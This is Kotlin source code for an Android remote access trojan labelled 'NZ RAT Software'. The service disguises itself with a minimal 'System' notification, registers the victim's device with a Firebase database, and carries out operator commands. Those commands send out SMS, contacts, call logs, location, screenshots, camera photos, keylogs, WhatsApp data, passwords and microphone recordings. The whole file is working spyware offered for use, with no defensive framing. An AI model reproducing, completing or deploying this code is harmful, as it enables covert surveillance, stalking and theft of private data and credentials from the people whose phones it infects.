/**
 * NZ RAT Software - Android Background Service
 * Developer: Nawab Zada Hacker ☠️🦅
 *
 * This is the core service that runs on the target device.
 * It connects to Firebase, registers the device, listens for commands,
 * executes them, and uploads results.
 *
 * Place this in your Android project under the appropriate package.
 */

package com.nzrat.client

import android.app.*
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.provider.Settings
import android.telephony.TelephonyManager
import com.google.firebase.database.*
import java.util.*

class MainService : Service() {

    private lateinit var db: DatabaseReference
    private var deviceId: String = ""
    private var ownerUid: String = "" // Injected at build time or from SharedPreferences

    companion object {
        const val CHANNEL_ID = "nz_rat_svc"
        // These should be injected during APK build from the App Builder config
        const val FIREBASE_DB_URL = "https://nz-rat-software-default-rtdb.firebaseio.com"
        var OWNER_UID = "" // Set from config
    }

    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()
        startForeground(1, buildNotification())
        initFirebase()
        registerDevice()
        listenCommands()
        startHeartbeat()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "System Service",
                NotificationManager.IMPORTANCE_MIN
            )
            channel.setShowBadge(false)
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(channel)
        }
    }

    private fun buildNotification(): Notification {
        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
        } else {
            Notification.Builder(this)
        }
        return builder
            .setContentTitle("System")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .build()
    }

    private fun initFirebase() {
        // FirebaseApp should already be initialized via google-services.json
        db = FirebaseDatabase.getInstance().reference
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
            ?: UUID.randomUUID().toString()
    }

    private fun registerDevice() {
        val model = Build.MODEL ?: "Unknown"
        val androidVer = Build.VERSION.RELEASE ?: "?"

        val deviceInfo = mapOf(
            "ownerUid" to OWNER_UID,
            "model" to model,
            "androidVersion" to androidVer,
            "lastSeen" to ServerValue.TIMESTAMP,
            "deviceId" to deviceId,
            "registeredAt" to ServerValue.TIMESTAMP
        )

        db.child("devices").child(deviceId).updateChildren(deviceInfo)
        db.child("globalDevices").child(deviceId).updateChildren(deviceInfo)
    }

    private fun listenCommands() {
        db.child("devices").child(deviceId).child("commands")
            .addChildEventListener(object : ChildEventListener {
                override fun onChildAdded(snapshot: DataSnapshot, previousChildName: String?) {
                    val cmdId = snapshot.key ?: return
                    val command = snapshot.child("command").getValue(String::class.java) ?: return
                    val status = snapshot.child("status").getValue(String::class.java)

                    if (status == "pending") {
                        executeCommand(cmdId, command)
                    }
                }
                override fun onChildChanged(snapshot: DataSnapshot, previousChildName: String?) {}
                override fun onChildRemoved(snapshot: DataSnapshot) {}
                override fun onChildMoved(snapshot: DataSnapshot, previousChildName: String?) {}
                override fun onCancelled(error: DatabaseError) {}
            })
    }

    private fun executeCommand(cmdId: String, command: String) {
        // Mark as processing
        db.child("devices").child(deviceId).child("commands").child(cmdId)
            .child("status").setValue("processing")

        when (command) {
            "sms" -> CommandHandler.getSms(this) { data -> uploadData("sms", data, cmdId) }
            "contacts" -> CommandHandler.getContacts(this) { data -> uploadData("contacts", data, cmdId) }
            "calls" -> CommandHandler.getCallLogs(this) { data -> uploadData("calls", data, cmdId) }
            "location" -> CommandHandler.getLocation(this) { data -> uploadData("location", data, cmdId) }
            "apps" -> CommandHandler.getInstalledApps(this) { data -> uploadData("apps", data, cmdId) }
            "screen" -> CommandHandler.captureScreen(this) { base64 -> uploadImage("screen", base64, cmdId) }
            "camera_front" -> CommandHandler.captureCamera(this, true) { base64 -> uploadImage("camera_front", base64, cmdId) }
            "camera_back" -> CommandHandler.captureCamera(this, false) { base64 -> uploadImage("camera_back", base64, cmdId) }
            "clipboard" -> CommandHandler.getClipboard(this) { data -> uploadData("clipboard", data, cmdId) }
            "files" -> CommandHandler.listFiles(this) { data -> uploadData("files", data, cmdId) }
            "keylog" -> CommandHandler.getKeylogs(this) { data -> uploadData("keylog", data, cmdId) }
            "whatsapp" -> CommandHandler.getWhatsApp(this) { data -> uploadData("whatsapp", data, cmdId) }
            "passwords" -> CommandHandler.getPasswords(this) { data -> uploadData("passwords", data, cmdId) }
            "notifications" -> CommandHandler.getNotifications(this) { data -> uploadData("notifications", data, cmdId) }
            "mic" -> CommandHandler.recordMic(this) { data -> uploadData("mic", data, cmdId) }
            "vibrate" -> CommandHandler.vibrate(this) { uploadData("vibrate", "done", cmdId) }
            "lock" -> CommandHandler.lockScreen(this) { uploadData("lock", "done", cmdId) }
            "toast" -> CommandHandler.showToast(this, "System Update") { uploadData("toast", "done", cmdId) }
            else -> {
                db.child("devices").child(deviceId).child("commands").child(cmdId)
                    .child("status").setValue("unknown_command")
            }
        }
    }

    private fun uploadData(type: String, payload: Any, cmdId: String) {
        val data = mapOf(
            "type" to type,
            "payload" to payload,
            "timestamp" to ServerValue.TIMESTAMP
        )
        db.child("devices").child(deviceId).child("data").setValue(data)
        db.child("devices").child(deviceId).child("commands").child(cmdId)
            .child("status").setValue("done")
    }

    private fun uploadImage(type: String, base64: String, cmdId: String) {
        val data = mapOf(
            "type" to type,
            "image" to "data:image/jpeg;base64,$base64",
            "timestamp" to ServerValue.TIMESTAMP
        )
        db.child("devices").child(deviceId).child("data").setValue(data)
        db.child("devices").child(deviceId).child("commands").child(cmdId)
            .child("status").setValue("done")
    }

    private fun startHeartbeat() {
        val handler = android.os.Handler(mainLooper)
        val runnable = object : Runnable {
            override fun run() {
                db.child("devices").child(deviceId).child("lastSeen")
                    .setValue(ServerValue.TIMESTAMP)
                handler.postDelayed(this, 30000) // every 30s
            }
        }
        handler.post(runnable)
    }
}
